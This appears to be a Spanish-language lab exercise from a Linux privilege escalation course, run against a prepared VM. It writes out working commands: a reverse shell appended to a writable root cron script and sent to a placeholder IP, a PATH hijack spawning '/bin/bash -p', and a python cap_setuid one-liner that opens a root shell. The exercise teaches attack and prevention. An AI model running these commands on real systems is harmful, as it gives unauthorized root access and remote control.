# 🏋️ Ejercicio 03: cron, PATH y capabilities

**Tiempo:** 60 min · **Blanco:** VM preparada para estos vectores

---

## 🎯 Objetivo

Escalar abusando de tareas programadas, PATH y capabilities.

## Paso 1: Cron job escribible

```bash
cat /etc/crontab
ls -la /ruta/al/script/que/corre/root
```

Si el script es escribible por ti:

```bash
echo 'bash -i >& /dev/tcp/TU_IP/4444 0>&1' >> /ruta/script.sh
# Espera a que el cron lo ejecute (listener en tu Kali)
```

**Responde:**
- ¿Recibiste una shell de root? ¿Cada cuánto corría el cron?

## Paso 2: PATH hijacking

Si un script o SUID llama a un comando sin ruta absoluta:

```bash
echo '/bin/bash -p' > /tmp/<comando>
chmod +x /tmp/<comando>
export PATH=/tmp:$PATH
/ruta/binario_vulnerable
id
```

**Responde:**
- ¿Qué comando sin ruta permitió el hijack?

## Paso 3: Capabilities

```bash
getcap -r / 2>/dev/null
```

Si encuentras `cap_setuid`:

```bash
# Ejemplo con python
/ruta/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
id
```

**Responde:**
- ¿Qué binario tenía capabilities peligrosas?

## Paso 4: Documenta

**Responde:**
- Para cada vector: qué lo hizo explotable y qué configuración lo habría evitado.

---

## ✅ Al terminar

- [ ] Escalé por un cron escribible
- [ ] Probé PATH hijacking
- [ ] Escalé con capabilities

[← sudo y SUID](02-sudo-suid.md) · [Siguiente: Cadena completa →](04-kernel-cadena.md)